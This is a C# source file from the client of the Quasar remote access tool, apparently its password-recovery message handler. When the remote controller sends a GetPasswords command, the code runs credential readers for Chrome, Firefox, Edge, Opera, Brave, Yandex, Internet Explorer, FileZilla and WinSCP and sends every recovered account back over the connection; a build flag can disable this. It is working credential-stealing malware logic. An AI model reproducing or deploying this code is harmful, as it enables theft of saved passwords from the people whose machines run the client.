#if RED_MODULES
using Quasar.Client.Recovery;
using Quasar.Client.Recovery.Browsers;
using Quasar.Client.Recovery.FtpClients;
#endif
using Quasar.Common.Messages;
using Quasar.Common.Models;
using Quasar.Common.Networking;
#if RED_MODULES
using System;
using System.Diagnostics;
#endif
using System.Collections.Generic;

namespace Quasar.Client.Messages
{
    public class PasswordRecoveryHandler : IMessageProcessor
    {
        public bool CanExecute(IMessage message) => message is GetPasswords;

        public bool CanExecuteFrom(ISender sender) => true;

        public void Execute(ISender sender, IMessage message)
        {
            switch (message)
            {
                case GetPasswords msg:
                    Execute(sender, msg);
                    break;
            }
        }

        private void Execute(ISender client, GetPasswords message)
        {
#if RED_MODULES
            List<RecoveredAccount> recovered = new List<RecoveredAccount>();

            var passReaders = new IAccountReader[]
            {
                new BravePassReader(),
                new ChromePassReader(),
                new OperaPassReader(),
                new OperaGXPassReader(),
                new EdgePassReader(),
                new YandexPassReader(), 
                new FirefoxPassReader(), 
                new InternetExplorerPassReader(), 
                new FileZillaPassReader(), 
                new WinScpPassReader()
            };

            foreach (var passReader in passReaders)
            {
                try
                {
                    recovered.AddRange(passReader.ReadAccounts());
                }
                catch (Exception e)
                {
                    Debug.WriteLine(e);
                }
            }

            client.Send(new GetPasswordsResponse { RecoveredAccounts = recovered });
#else
            client.Send(new GetPasswordsResponse { RecoveredAccounts = new List<RecoveredAccount>() });
#endif
        }
    }
}
